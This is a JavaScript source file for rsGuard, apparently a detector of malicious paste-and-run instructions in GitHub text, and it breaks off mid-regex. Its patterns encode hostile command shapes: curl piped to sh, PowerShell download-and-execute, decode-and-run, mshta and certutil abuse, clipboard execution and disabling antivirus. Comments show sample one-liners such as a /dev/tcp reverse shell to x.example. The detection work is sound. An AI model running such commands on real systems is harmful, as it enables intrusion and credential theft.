// rsGuard. Copyright (C) 2026 Revengesuzuki
// SPDX-License-Identifier: GPL-3.0-or-later
// Additional terms: see NOTICE
import { splitComments } from './comments.js';
import { INSTALLERS } from './installers.js';
import { isAsked, says } from './languages.js';
import { FILE_HOSTS, SHORTENERS, RULE } from './rules.js';
import { asCmd, asShell, asShown, brief, clean, decodeBlobs, decoded, decodeTags, FOLD_LIMIT, foldLookalikes, hiddenDataLength, inSight, narrow, oneLine, openAlerts, plainLinks, plainSigns, settleFences, unfold, withoutFences, withoutFolded, withoutMarks, withoutStyle, withoutTags, withoutTitles, withoutUnseen, outsideCode } from './normalize.js';
import { steppedDownloads } from './steps.js';

const MAX_INPUT = 140_000; // the longest GitHub text is a release note, 125,000 characters
// brackets count in pairs, as in fix(1).zip
const URL_RE = /https?:\/\/(?:\[[\da-f:.]{2,45}\][^\s<>"'`|)\]};,]{0,500}|(?:\([^\s<>"'`|()\]};,]{0,100}\)|[^\s<>"'`|)\]};,]){3,8000})/gi;
const TARGET = '(https?:\\/\\/(?:\\([^\\s()<>]{0,100}\\)|[^\\s)>]){3,8000})';

const FETCHERS = 'irm|iwr|invoke-restmethod|invoke-webrequest|start-bitstransfer|curl(?:\\.exe)?|wget(?:\\.exe)?';
const PS_FETCH = new RegExp(`\\b(?:${FETCHERS}|download(?:string|file|data)(?:task)?(?:async)?|openread(?:task)?(?:async)?|get(?:string|bytearray|stream)?async|(?:http)?webrequest\\]::create|resolve-dnsname|winhttprequest|xmlhttp)\\b`, 'i');
// PowerShell is fine with an address that has no https://
const LABEL = '(?:[a-z0-9_\\u00a1-\\uffff]|%[2-7][\\da-f])(?:[a-z0-9_\\u00a1-\\uffff-]|%[2-7][\\da-f]){0,62}';
// a name, or an address as [2001:db8::1], 3405803781 or 0xCB007105
const HOST = `(?:${LABEL}(?:(?:[.\\u3002]|%2e)${LABEL}){1,5}|\\[[\\da-f:.]{2,45}\\]|\\d{8,10}|0x[\\da-f]{8})`;
const BARE_HOST = new RegExp(`\\b(?:${FETCHERS})\\s{1,5}(?:-[\\w-]{1,20}(?:\\s{1,5}|:\\s{0,3})(?:[\\w/]{1,20}\\s{1,5})?){0,6}["']{0,2}(?:https?:/(?!/))?(${HOST}\\.?(?::\\d{1,5})?(?:[/?#][^\\s"'\`|);]{0,200})?)(?=["'\`\\s)}|;^]|$)`, 'gi');
// the word has to be the command itself, not "curl" in a sentence
const COMMAND_FETCH = new RegExp(`(?:^|[^\\w.-])(?:${FETCHERS})(?=["']?(?:\\s|$))([\\s\\S]{0,4000})`, 'i');
const BUILT_ADDRESS = new RegExp(`\\b(?:${FETCHERS})\\s{1,5}(?:-[\\w-]{1,20}(?::|\\s{1,5})(?:[\\w./]{1,30}\\s{1,5})?){0,6}["']?(?:https?:\\/\\/)?[($@]|\\b(?:download(?:string|file|data)(?:task)?(?:async)?|openread(?:task)?(?:async)?|get(?:string|bytearray|stream)?async|webrequest\\]::create)\\s{0,3}(?:\\.invoke)?[\\s(]{1,4}["']?[($@]`, 'i');
const JOINED = /-join\b|\[string\]::(?:join|concat|format)|["']\s{0,3}-f\s{0,3}["'$]|-replace\b|\.(?:replace|substring|insert|remove)\(|\[array\]::reverse|\[-1\.\.|["')\w]\s{0,3}\+\s{0,3}["'($]/i;
// iex is also the Elixir shell, so leave `iex -S mix` and `iex>` prompts alone. Behind a | it is no prompt.
const PS_RUN = /\biex\b(?![^\S\n]*(?:(?<!\|\s{0,9}(?:[&.]\s{0,3})?iex[^\S\n]{0,9})>|\(\d+\)>|-S\b|--\w))|\binvoke-expression\b|\bscriptblock\]::create|\bstart-process\b|\bsaps\b|\binvoke-item\b|&\s{0,3}\(?["']?\$\w|\|\s{0,5}(?:powershell|pwsh|cmd)(?:\.exe)?\b|\[(?:system\.)?reflection\.assembly\]::load|\binvoke-command\b|(?:^|[;|&]\s{0,5})\.\s{1,3}["']?\$\w|[&.]\s{0,3}\(\s{0,3}(?:gcm|gal|get-command|get-alias)\s{1,3}["']?[\w-]{0,20}[*?[]|[&.]\s{0,3}\(\s{0,3}['"][^\n|;]{1,20}[^\n;]{1,60}\)\s{0,3}\(\s{0,3}(?:irm|iwr|invoke-(?:rest|web)\w{3,10})\b|\.(?:invokescript|addscript)\s{0,3}\(|\b(?:powershell|pwsh)(?:\.exe)?\s[^\n;|]{0,80}?-c(?:o\w{0,6})?\s{1,3}(?:["']?\$(?:\(|\{?\w{1,40}\}?(?![\w.:]|\s{0,3}=)))/i;
const PS_HINT = /\b(?:powershell|pwsh|irm|iwr|iex|invoke-\w{3,20}|new-object|downloadstring|scriptblock|webclient|httpclient|executioncontext)\b/i;
const FOLDER = '(?:\\/[\\w./-]{0,60}\\/)?';
// "| python3 -c 'print(...)'" and "| python3 parse.py" only read the answer, unless the code runs what it gets
const READS = `(?![\\d.]{0,5}[^\\S\\n]{1,5}(?:-m\\s{1,3}json\\.tool\\b|(?:-\\w{1,8}\\s{1,3}){0,3}-\\w{0,6}[cep]\\b(?![\\s\\S]{0,1500}(?:exec|eval|\\b(?:system|popen|spawn|subprocess|child_process|passthru|qx|vm|runpy|pickle|marshal|importlib|getattr|globals|__\\w{1,20}__|new\\s{1,3}function)\\b))|[\\w./~-]{1,100}\\.(?:py|m?js|rb|pl|php)\\b))`;
const STARTERS = 'sudo|doas|exec|nohup|command|time|timeout|nice|setsid|stdbuf|busybox|run0|pkexec|unbuffer|ionice|chronic|caffeinate';
// they take a program from a pipe only when nothing else stands behind them, or a -
const RUNS_LINES = `(?:g|m|n)?awk\\s[^\\n|]{0,200}?\\bsystem\\(\\s{0,3}\\$|sed\\s{1,3}(?:-\\w{1,3}\\s{1,3}){0,3}["']?(?:s(?:/[^/\\n]{0,80}/[^/\\n]{0,80}/|#[^#\\n]{0,80}#[^#\\n]{0,80}#|,[^,\\n]{0,80},[^,\\n]{0,80},)[gpI\\d]{0,3}|\\d{0,4})e[gpI\\d]{0,3}(?=["'\\s;&|)]|$)`; // awk '{system($0)}' and sed 's/^/ /e'
const BY_PIPE = `${RUNS_LINES}|(?:nu|elvish|xonsh|parallel)(?=\\s{0,3}(?:$|[\\n;&|)"'\`]|-(?![\\w-])))|make\\s{1,3}(?:-[a-eg-z]\\w{0,8}\\s{1,3}){0,2}-f\\s{0,3}-(?![\\w-])|(?:(?:npx|bunx)\\s{1,3}(?:-\\w{1,5}\\s{1,3}){0,2})?tsx(?=\\s{0,3}(?:$|[\\n;&|)"'\`]|-(?![\\w-])))|(?:lua|tclsh|crontab|bun(?:\\s{1,3}run)?|deno\\s{1,3}run(?:\\s{1,3}-{1,2}[\\w=-]{1,30}){0,6})\\s{1,3}-(?![\\w-])|at\\s{1,3}(?:now|midnight|noon|teatime)\\b|wsl(?:\\.exe)?(?=\\s{0,3}(?:$|[\\n;&|)"'\`]))`;
const INTERPRETER = `(?:[({]\\s{0,3}(?:cd\\s[^\\n|&;]{1,60}(?:&&|;)\\s{0,3})?)?(?:(?:${STARTERS}|wsl(?:\\.exe)?)\\s{1,5}(?:(?:-[ugpna]\\s{1,3}[\\w-]{1,32}|-[\\w=-]{1,30}|\\d{1,6}[smhd]?)\\s{1,5}){0,4}){0,3}(?:(?:chroot|flock)\\s{1,3}(?:-{1,2}[\\w=-]{1,20}\\s{1,3}){0,3}[^\\s|;&-][^\\s|;&]{0,80}\\s{1,3}|script\\s{1,3}(?:-{1,2}[\\w-]{1,10}\\s{1,3}){0,3}-\\w{0,4}c\\s{1,3}["']?)?(?:${FOLDER}env\\s{1,5}(?:-{1,2}[\\w-]{1,20}\\s{1,3}){0,3})?(?:\\w{1,40}=\\S{0,120}\\s{1,5}){0,4}["'\\\\]?${FOLDER}(?:(?:(?:ba|z|da|k|fi|a|c|tc)?sh|osascript)\\b(?![^\\S\\n]{1,5}[\\w.~/][\\w.~/-]{0,100}\\.(?:ba|z)?sh(?![\\w.-]))|\\$\\{?SHELL\\b|(?:\\.|source)\\s{1,3}/dev/(?:stdin|fd/0)\\b|(?:python3?|perl|ruby|node|php)\\b${READS}|${BY_PIPE})`;
// they pass on what they get
const FILTER = `\\s{0,5}(?:sudo\\s{1,5})?${FOLDER}(?:tee|tac|rev|cat|head|tail|gunzip|g?zip|zcat|xz|unxz|xzcat|bunzip2|bzip2|bzcat|zstd|unzstd|zstdcat|lz4|brotli|funzip|tar|gpg|pv|tr|sed|awk|grep|cut|jq|sort|uniq|fold|iconv|dos2unix|base64|base32|xxd|openssl|perl|python3?|ruby|node|php)\\b`;
// a | in quotes does not end the command, as in sed 's|a|b|'. A \| does, because a table on GitHub needs the \ and does not show it.
const QUOTED = `(?:[^\\n|'"\\\\]|\\\\(?:[^\\n|]|(?=\\|))|'(?:[^'\\n]{0,300}'|(?![^'\\n]{0,300}'))|"(?:(?:[^"\\\\\\n]|\\\\[^\\n]){0,300}"|(?!(?:[^"\\\\\\n]|\\\\[^\\n]){0,300}")))`;
const pipeInto = (before, char, from = '\\b(?:curl|wget)\\b') => new RegExp(`${before}${from}${char}{0,600}(?:\\|&?(?:${FILTER}${char}{0,120}\\|&?){0,20}(?:\\s{0,5}tee\\b${char}{0,120}>\\()?|>\\s{1,3}>\\()\\s{0,5}${INTERPRETER}`, 'i');
// where the whole command stands in quotes, the next quote ends it: echo 'curl ...' | sh
const SH_PIPES = [pipeInto('', QUOTED), pipeInto(`["'][^"'\\n|]{0,80}`, '[^\\n|]')];
// other programs that fetch text. Some of their names are plain words, so there has to be an address behind them.
const OTHER_PIPES = pipeInto('(?:^|[;&|(`$]\\s{0,3}|\\n\\s{0,8})(?:sudo\\s{1,3})?', QUOTED, `(?:${FOLDER}(?:nc|ncat|netcat|telnet|socat|ssh|dig|host|nslookup|lynx|w3m|e?links|lwp-request|get|fetch|ftp|https?|xhs?|curlie|aria2c|axel|wget2|openssl\\s{1,3}s_client)\\s(?=[^\\n|]{0,300}[\\w-]\\.[\\w-])|${FOLDER}gh\\s{1,3}(?:gist\\s{1,3}view|api)\\s)`);
// bash </dev/tcp/x.example/80. A test whether a port is open looks almost the same, but runs nothing that comes back.
const SOCKET_SHELL = /(?:^|[^\w.-])(?:ba|z|da|k)?sh(?:\s{1,3}-i)?\s{0,3}(?:\d?[<>]{1,2}&?|&>)\s{0,3}\/dev\/(?:tcp|udp)\/[^\s/]{1,200}\/\d|\/dev\/(?:tcp|udp)\/[^\s/]{1,200}\/\d{1,5}[^\n|;&]{0,200}\|\s{0,3}(?:sudo\s{1,3})?(?:ba|z|da|k)?sh\b|\bexec\s{1,3}(\d{1,3})<>\s{0,3}\/dev\/(?:tcp|udp)\/[\s\S]{0,300}[^\w.-](?:ba|z|da|k)?sh\b[^\n]{0,20}<&\s{0,2}\1|\bexec\s{1,3}(\d{1,3})<>\s{0,3}\/dev\/(?:tcp|udp)\/[\s\S]{0,400}<&\s{0,2}\2(?!\d)[^\n]{0,80}\|\s{0,3}(?:(?:sudo\s{1,3})?(?:ba|z|da|k)?sh\b|while\s{1,3}read\s{1,3}(?:-r\s{1,3})?(\w{1,20})\s{0,3};\s{0,3}do\s{1,3}["']?\$\{?\3\b)/i;
// Deno runs an address without a download of its own. With these flags the program may do anything.
// what the next terminal, the login or a clock starts: curl x >> ~/.bashrc, curl x | sudo tee /etc/profile.d/a.sh
const STARTUP = '(?:(?:~|\\$\\{?HOME\\}?|/root|/(?:home|Users)/[\\w.$-]{1,40})/\\.(?:bashrc|zshrc|zshenv|zprofile|zlogin|bash_profile|bash_login|profile|config/(?:autostart/[\\w.-]{1,60}\\.desktop|fish/config\\.fish))|/etc/(?:cron(?:tab|\\.[\\w/.-]{1,60})|profile(?:\\.d/[\\w.-]{1,60})?|bash\\.bashrc|rc\\.local))(?![\\w./-])';
export const STARTUP_LOAD = new RegExp(`\\b(?:curl|wget)(?:\\.exe)?(?=\\s)[^\\n|;&]{0,400}(?:\\|\\s{0,3}(?:sudo\\s{1,3})?tee\\s{1,3}(?:-{1,2}\\w{1,8}\\s{1,3})?|>{1,2}|\\s-[a-zA-Z]{0,8}[oO]|\\s--output(?:-document)?(?:=|(?=\\s)))\\s{0,3}["']?${STARTUP}`);
const DENO_RUN = /\bdeno(?:\.exe)?\s{1,3}(?:run\s{1,3})?(?=[^\n;|&]{0,200}(?<=\s)(?:-[a-z]{0,4}A[a-z]{0,4}|--allow-(?:all|run|ffi))(?![\w-]))(?=[^\n;|&]{0,300}\s["']?https?:\/\/(?!deno\.land\/|jsr\.io\/|esm\.sh\/))/;
// php -r "eval(file_get_contents('https://...'));"
const INLINE_CODE = /\b(?:node|bun|perl|ruby|php|py(?:thon)?[\d.]{0,5})(?:\.exe)?\s{1,3}(?:-[\w:=-]{1,30}\s{1,3}){0,3}-\w{0,3}[cer]\s{0,3}["'](?=[^\n]{0,600}https?:\/\/\w)(?=[^\n]{0,600}\b(?:fetch|get|open|urlopen|file_get_contents|request)\s{0,2}[("'])[^\n]{0,600}\b(?:eval|exec|system|runinthiscontext|new\s{1,3}function)\b/i;
const PS_ARGUMENT = /\b(?:powershell|pwsh)(?:\.exe)?\s{1,3}(?:-\w{1,20}(?:\s{1,3}(?!-)\w{1,20})?\s{1,3}){0,6}(?:(?:[$&]?\(|&?\{)\s{0,3}){1,5}(?:irm|iwr|invoke-restmethod|invoke-webrequest|curl|wget)(?:\.exe)?\s(?:[^)\n]|(?<=\|[ \t]{0,3})\n){1,400}\)(?:\.(?:content|tostring\(\)))?\s{0,3}(?:$|-join\b|["'`;&|)}\n])|\b(?:powershell|pwsh)(?:\.exe)?\s[^\n;|(]{0,80}?-c(?:o\w{0,6})?\s{1,3}[$&]?\((?:[^\n;]|(?<=\|[ \t]{0,3})\n){0,300}\b(?:download(?:string|data)(?:taskasync)?|webrequest\]::create|getstringasync|openread)\b/i;
const CURL_TALK = /\b(?:curl|wget)(?:\s{1,3}-{1,2}[\w-]{1,20}){0,4}\s{0,3}(?:\.{2,3}|<[\w -]{1,20}>|url)?\s{0,3}\|/i;
const GET = `(?:!\\s{1,3})?(?:(?:${STARTERS}|env|xargs|builtin)\\s{1,3}(?:-[\\w=-]{1,20}\\s{1,3}){0,3}|\\w{1,30}=[^\\s;|&]{0,120}\\s{1,3}){0,4}(?:\\$\\(\\s{0,3}(?:echo|which|command\\s{1,3}-v)\\s{1,3})?[\"'\\\\]?${FOLDER}(?:(?:curl|wget2?|curlie|aria2c)\\b|(?:lynx|w3m|e?links|lwp-request|xhs?|https?|fetch)(?=\\s[^\\n)]{0,200}[\\w-]\\.[\\w-]))`;
const SH_SUBST = new RegExp(`\\b(?:(?:ba|z|da)?sh\\s{1,5}-c|eval|source|(?:python3?|perl|ruby|node|php|osascript)\\s{1,5}-[cer])\\s{1,5}["']?(?:\\$\\(|<\\(|\`)\\s{0,5}${GET}|(?:\\b(?:ba|z|da)?sh|\\bsource|\\b(?:python[\\d.]{0,5}|perl|ruby|node|php|osascript)|(?:^\\s{0,8}(?:(?:[-*+>$%]|#{1,6}|\\d{1,2}[.)])\\s{1,4}){0,2}|[;&|({"'\`:]\\s{0,3}|\\b(?:then|do|else)\\s{1,3})\\.)\\s{1,5}[<=]\\(\\s{0,5}${GET}|\\b(?:ba|z|da)?sh\\s{0,3}<<<\\s{0,3}["']?(?:\\$\\(|\`)\\s{0,5}${GET}|\\b(?:ba|z|da)?sh\\s{0,3}<<-?\\s{0,3}["']?\\w{1,20}["']?\\s{0,3}\\n\\s{0,8}(?:\\$\\(|\`)\\s{0,5}${GET}`, 'im');
const SH_FETCH = /\b(?:curl|wget)\b[^\n]{0,600}/i;
const SH_THEN_RUN = /\bchmod\s{1,5}(?:\+x|[0-7]{3,4}|[ua]\+x)\b[^\n]{0,200}(?:&&|;|\n)\s{0,5}(?:sudo\s{1,5})?(?:\.\/|\/tmp\/|~\/|\$)/i;
// curl -o a.dmg ... && hdiutil attach ... && open /Volumes/...
const DISK_THEN_RUN = /\b(?:curl|wget)\b[^\n]{0,400}\.(?:dmg|iso)\b[^\n]{0,300}(?:&&|;|\n)\s{0,5}hdiutil\s{1,3}(?:attach|mount)\b[^\n]{0,300}(?:&&|;|\n)\s{0,5}open\b/i;
const PYTHON_FETCH = /\bpython[\d.]{0,5}(?:\.exe)?\s{1,3}(?:-\w{1,3}\s{1,3}){0,2}-\w{0,3}c\s(?=[^\n]{0,600}https?:\/\/\w)[^\n]{0,400}\b(?:exec|eval)\s{0,2}\([^\n]{0,200}\b(?:urlopen|requests\s{0,2}\.\s{0,2}get|httpx\s{0,2}\.\s{0,2}get)\b/i;
const CMD_THEN_RUN = /\b(?:curl|wget)(?:\.exe)?\b[^\n]{0,400}(?:&&?|;)\s{0,5}(?:start\s{1,5}(?:""\s{0,3})?)?["']?(?:explorer(?:\.exe)?\s{1,3}\/select,\S{1,200}\.(?:msi|exe|js|vbs|hta|bat|cmd|lnk)\b|(?:wscript|cscript|mshta|rundll32|regsvr32|msiexec|powershell)(?:\.exe)?\s|%\w{2,20}%\\|(?:\.\\)?[\w.-]{1,100}\.(?:exe|bat|cmd|vbs|js|hta|msi|ps1)\b)/i;
const DECODE_RUN = new RegExp(`\\b(?:base(?:64|32)\\s{1,5}(?:-i?d\\w{0,2}|-D|--d\\w{0,5})|xxd\\s{1,5}-r|openssl\\s{1,5}(?:enc|base64)\\b[^\\n|]{0,80}-d)\\b[^\\n]{0,200}\\|\\s{0,5}${INTERPRETER}|(?:^|[^\\w./-])${FOLDER}rev\\s{0,3}(?:<<<[^\\n]{0,4000}?)?\\|\\s{0,5}${INTERPRETER}|\\b(?:echo|printf)\\b[^\\n]{1,3000}\\|\\s{0,3}${FOLDER}tr\\s{1,3}["'\\\\]{0,5}\\[?[a-z\\d]{1,60}-[a-z][^\\n|]{3,80}\\|\\s{0,5}${INTERPRETER}|\\btr\\s{1,3}["'\\\\]{0,5}a-za-z["'\\\\]{0,5}\\s{1,3}["'\\\\]{0,5}n-za-mn-za-m["'\\\\]{0,5}\\s{0,3}\\|\\s{0,5}${INTERPRETER}|\\b(?:eval|source|osascript)\\b[^\\n]{0,20}(?:\\$|<)\\([^\\n]{0,60}?[a-z\\d+/]{16,4000}[^\\n]{0,40}\\b(?:base64\\s{1,5}(?:-d|-D|--decode)|openssl\\s[^\\n|)]{0,60}-d\\b|xxd\\s{1,5}-r)|\\b(?:ba|z)?sh\\b[^\\n]{0,20}(?:\\$|<)\\([^\\n]{0,4000}\\bbase64\\s{1,5}(?:-d|-D|--decode)`, 'i');
// printf '\x63\x75...' | sh
const BYTES_RUN = new RegExp(`\\b(?:printf|echo)\\b[^\\n|]{0,200}(?:\\\\{1,4}x[\\da-f]{2}|\\\\{1,4}0?[0-7]{3}){3}[^\\n|]{0,4000}\\|\\s{0,5}${INTERPRETER}`, 'i');
const PS_ENCODED = /\b(?:powershell|pwsh)(?:\.exe)?\b[^\n]{0,300}\s[-/]e(?:n(?:c(?:o\w{0,12})?)?|c)?\s{1,5}["']?[a-z0-9+/=]{24}/i;
const FROM_BASE64 = /\bfrombase64string\b/i;
const CHAR_CODES = /(?:\[char\]\s{0,3}\(?(?:0x)?[\da-f]{2,4}[^\n]{0,40}){3}|(?:\b\d{2,5}\s{0,2},\s{0,2}){8}[^\n]{0,80}\[char/i;
// C:\\Program Files\\A\\B with doubled signs, as in JSON, is no remote folder
const REMOTE = '(?:https?:|(?<![\\w)]|(?<!/)\\b[a-z]:)\\\\\\\\[\\w.-]{1,100}(?:@\\w{1,6}){0,2}\\\\)';
const COVERT_TOOL = [
  new RegExp(`\\bmshta(?:\\.exe)?["']?\\s{1,5}["']?(?:${REMOTE}|(?:javascript|vbscript|about(?!:blank\\b)):)`, 'i'),
  new RegExp(`\\b(?:regsvr32|rundll32|wscript|cscript|regasm|installutil|cmstp|odbcconf)(?:\\.exe)?["']?(?=\\s)[^\\n[\\]\\x60]{0,200}${REMOTE}`, 'i'),
  /\bfinger(?:\.exe)?\s{1,5}[\w.-]{0,60}@[\w.-]{3,100}[^\n]{0,60}\|/i,
  /\bnslookup(?:\.exe)?\b[^\n]{0,200}\|[^\n]{0,200}\b(?:powershell|pwsh|cmd|iex)\b/i,
  /\b(?:net\s{1,3}use|pushd)\b[^\n]{0,60}\\\\[\w.-]{1,100}@(?:ssl|\d{2,5})\b[^\n]{0,300}&/i,
  /\bconhost(?:\.exe)?\b[^\n]{0,40}--headless\b[^\n]{0,60}\b(?:powershell|pwsh|cmd|mshta|curl)\b(?:[^\n]{0,200}\b(?:irm|iwr|invoke-|curl|https?:)|[^\n]{0,200}\s[-/]e(?:nc?\w{0,12}|c)?\s)/i,
  /\becho\b[^\n]{0,200}\bcreateobject\b[^\n]{0,400}(?:winhttp|xmlhttp|wscript\.shell)/i,
  /\b(?:search-ms|ms-(?:word|excel|powerpoint|msdt)):[^\s]{0,80}(?:https?:|\\\\)/i,
  /\bcurl\b[^\n|]{0,400}\|\s{0,5}(?:nohup\s{1,5})?osascript\b/i,
  // finger, or a program named only by where f*n*er, whose answer is run line by line
  /\bfor\s{1,3}\/f\b[^\n]{0,80}?\bin\s{0,3}\(?[^\n]{0,60}?(?:\bfinger(?:\.exe)?\s{1,5}[\w.-]{0,60}@|\bwhere(?:\.exe)?\s[^'\n]{0,40}?[*?][\w.]{1,12}[*?])/i,
  /\bpcalua(?:\.exe)?["']?\s{1,5}-a\s[^\n]{0,200}(?:\\\\|https?:|\b(?:mshta|powershell|pwsh|cmd|rundll32|wscript|cscript|msiexec)\b|%(?:public|temp|appdata|localappdata)%)/i,
  // a program from a remote folder, under a harmless name
  /\bpushd\s{1,3}["']?\\\\[\w.-]{3,100}\\[^\n&]{0,200}&{1,2}[^\n]{0,20}\b(?:rundll32|regsvr32|mshta|wscript|cscript)\b/i,
  /(?<=[\w.-]{3})@ssl(?:@\d{1,5})?\\[^\s&|]{0,300}(?:["']?\s{0,3}&|\.(?:lnk|exe|hta|js|vbs|cmd|bat|dll)\b)/i,
  /\bnet\s{1,3}use\s{1,3}[a-z*]:?\s{1,3}["']?https?:[^\n]{0,300}&\s{0,3}["']?[a-z]:\\/i,
  // a script that the page has left in the cache of the browser
  /\bfor\s{1,3}\/r\b[^\n]{0,300}\bcopy\b[^\n]{0,100}\.(?:bat|cmd|ps1|exe|js|vbs)\b[^\n]{0,60}&/i,
  /\b(?:powershell|pwsh)\b[^\n]{1,200}\b(?:get-clipboard\b[^\n]{0,200}\|\s{0,3}(?:iex|invoke-expression)\b|(?:iex|invoke-expression)[\s("$]{1,5}get-clipboard\b)/i,
  // the same without PowerShell in front, and on a Mac: pbpaste | sh, eval "$(pbpaste)"
  /(?:^|[\s;&|"'({=])(?:gcb|get-clipboard)\b[^\n]{0,200}\|\s{0,3}(?:iex|invoke-expression)\b/i,
  /(?:^|[\s;&|"'({`])(?:pbpaste|xclip|xsel|wl-paste)\b[^\n|;&]{0,60}\|\s{0,3}(?:sudo\s{1,3})?(?:\/[\w/]{1,20}\/)?(?:env\s{1,3})?(?:ba|z|da|k)?sh\b(?![^\S\n]{1,3}-n\b)/i,
  /\b(?:eval|source|(?:ba|z|da|k)?sh\s{1,3}(?:-c|<<<))\s{1,3}["']?(?:\$\(|<\(|`)\s{0,3}(?:pbpaste|xclip|xsel|wl-paste)\b/i,
  // the answer of a server as AppleScript
  /\brun\s{1,3}script\b[^\n]{0,40}\bdo\s{1,3}shell\s{1,3}script\b[^\n]{0,20}\b(?:curl|wget)\b/i,
  // the brackets around a plain text are gone by now, see unfold
  /\bwindowsinstaller\.installer\b[^\n]{0,300}\binstallproduct\s{0,3}[("']/i,
  /\bapplescript:\/\/com\.apple\.scripteditor\S{0,60}[?&]script=/i,
];
const SYSTEM_TOOL = [
  new RegExp(`\\b(?:msiexec|msbuild|forfiles|hh)(?:\\.exe)?(?=\\s)[^\\n[]{0,200}${REMOTE}`, 'i'),
  /\bcertutil(?:\.exe)?\b[^\n]{0,200}[-/](?:urlcache\b|verifyctl\b[^\n]{0,100}https?:)/i,
  /\bbitsadmin(?:\.exe)?\b[^\n]{0,200}\/transfer\b/i,
  /\bcurl(?:\.exe)?\s(?=[^\n|]{0,300}[.:])[^\n|]{0,400}\|\s{0,5}(?:(?:more|findstr|find|sort)\b[^\n|]{0,60}\|\s{0,5}){0,3}cmd(?:\.exe)?(?![\w.-])/i,
  /\bcurl(?:\.exe)?\s(?=[^\n|]{0,300}[.:])[^\n|]{0,400}\|\s{0,5}\(?\s{0,3}(?:(?:cmd|start)(?:\.exe)?[^\n]{0,40}[\s"])?set\s{1,3}\/p\s{1,3}"?(\w{1,20})=[^\n]{0,80}[%!]\1[%!]/i,
  /\bfor\s{1,3}\/f\b[^\n]{0,80}?\bin\s{0,5}\(?\s{0,3}["'`]{0,2}\s{0,3}(?:curl|powershell|pwsh|mshta|certutil)\b(?=[^\n]{0,300}(?:https?:|\.\w))[^\n]{0,400}?[)"'`]\s{0,3}do\s{1,3}@?\(?\s{0,3}(?:(?:call|start|cmd(?:\.exe)?\s{1,3}\/\w)\s{1,3})?["']?%/i,
  /\bssh\b[^\n]{0,80}-o\s{0,3}["']?LocalCommand\b/i,
  /\bssh(?:\.exe)?\s(?=[^\n|]{0,300}\w@\w)[^\n|]{0,300}\|\s{0,5}cmd(?:\.exe)?(?![\w.-])/i,
];
const STEALTH = /-w(?:i(?:n(?:d\w{0,9})?)?)?\s{1,5}(?:h(?:id(?:den)?)?|1)\b|-e(?:xecutionpolicy|p|x|xec)\s{1,5}(?:bypass|unrestricted)\b|\bstart\s{1,3}(?:""\s{0,3})?\/min\b|\bnohup\b/i;
const SECURITY_OFF = /\bset-mppreference\b[^\n]{0,80}-disable|\badd-mppreference\b[^\n]{0,80}-exclusion|\bspctl\b[^\n]{0,20}--(?:master|global)-disable|\bcsrutil\s{1,3}disable|\b(?:disable|turn\s{1,3}off|deactivate|pause)\s{1,3}(?:your\s{1,3}|the\s{1,3}|windows\s{1,3}|any\s{1,3})?(?:antivirus|anti-virus|windows\s{1,3}defender|defender|real-?time\s{1,3}protection|smart\s?screen|gatekeeper)\b/i;
const QUARANTINE = /\bxattr\s{1,5}(?:-\w{1,4}\s{1,5}){0,3}(?:com\.apple\.quarantine\b|-c|\/|~|\$)|\bxattr\s{1,5}-\w{0,3}[cd]/i;
const PASSWORD_PROMPT = /\bdisplay\s{1,3}dialog\b[^\n]{0,400}\bhidden\s{1,3}answer\b|\bget-credential\b[^\n]{0,300}(?:\birm\b|\biwr\b|invoke-)|\bdscl\b[^\n]{0,60}-authonly\b/i;

const PLACE = '(?:powershell|terminal|cmd|command\\s{1,2}prompt|run\\s{1,2}(?:dialog|box|window)|(?:browser\\s{1,2}|devtools\\s{1,2}|dev\\s{1,2}tools\\s{1,2}|javascript\\s{1,2})?console|address\\s{1,2}bar|script\\s{1,2}editor)';
const PASTE_RUN = new RegExp(`\\bwin(?:dows)?(?:\\s{1,3}(?:key|logo))?\\s{0,3}(?:\\+|-)\\s{0,3}[rx]\\b|\\bpaste\\s{1,3}(?!the\\s(?:output|error|log|result))(?:[^\\s.]{1,30}\\s{1,3}){0,8}(?:in|into|inside)\\s{1,3}(?:[^\\s.]{1,20}\\s{1,3}){0,4}${PLACE}\\b|\\bopen\\s{1,3}(?:[^\\s.]{1,20}\\s{1,3}){0,4}${PLACE}\\b[^\\n]{0,80}\\bpaste\\b(?!\\s{1,3}the\\s(?:output|error|log|result))`, 'i');
// in a browser console the pasted script is the attack, no download needed
const BROWSER_PASTE = /\bjavascript:\s{0,3}\S|\bfetch\(\s{0,3}["'`]https?:[^\n]{0,200}\beval\b|\beval\(\s{0,3}(?:atob|await)\b/i;
const RUN_REQUEST = new RegExp(`\\b(?:run|execute|enter|use|type)\\s{1,3}(?:this|it|the\\s{1,3}following|these|that|below)\\b[^\\n]{0,60}\\b${PLACE}\\b|\\b(?:in|open)\\s{1,3}(?:[^\\s.]{1,20}\\s{1,3}){0,3}${PLACE}\\b[^\\n]{0,40}\\b(?:run|execute|enter)\\s{1,3}(?:this|it|the\\s{1,3}following)\\b|\\brun\\s{1,3}(?:this|the\\s{1,3}following)\\s{1,3}(?:command|script|fix|one-?liner)\\b|\\b(?:in|with|using|via)\\s{1,3}(?:an?\\s{1,3})?(?:\\w{1,13}\\s{1,3})?${PLACE}(?:\\s{1,3}\\([^)\\n]{1,60}\\))?\\s{0,3}:|\\bpaste\\s{1,3}(?:this|it|the\\s{1,3}(?:code|line|command))\\b`, 'i');
const FAKE_CHECK = /\b(?:i(?:'|\s{1,3}a)m\s{1,3}not\s{1,3}a\s{1,3}robot|(?:re)?captcha\s{1,3}(?:verification|id)|verification\s{1,3}(?:id|code|hash)\s{0,3}[:#]|verify\s{1,3}(?:that\s{1,3})?you\s{1,3}are\s{1,3}(?:human|not)|cloudflare\s{1,3}(?:id|verification|ray))/i;
const FIX_CLAIM = /\b(?:this|it|that|which)\s{1,3}(?:\w{1,10}\s{1,3})?(?:fixed|solved|resolved|cleared|sorted)\s{1,3}(?:it|this|that|my|the|everything|for\s{1,3}me)\b|\b(?:this|that)\s{1,3}(?:fixes|solves|resolves)\s{1,3}(?:it|the\s{1,3}(?:issue|problem|error|bug|crash))\b|\bit\s{1,3}worked\s{1,3}after\s{1,3}(?:i|that|this|running)\b|\b(?:fixed|solved|resolved|sorted|cleared)\s{1,3}(?:it|this|that|my\s{1,3}\w{1,15}|the\s{1,3}(?:same\s{1,3})?(?:issue|problem|error|bug|crash))\b|\b(?:worked|works|did\s{1,3}the\s{1,3}trick)\s{1,3}for\s{1,3}me\b|\b(?:hasn|haven)['’]?t\s{1,3}(?:\w{1,12}\s{1,3}){1,3}since\b|\bstopped\s{1,3}(?:right\s{1,3}after|completely|after\s{1,3}that)\b|\bto\s{1,3}fix\s{1,3}your\s{1,3}\w{1,12}\b|\b(?:download|use|try)\s{1,3}(?:the|this)\s{1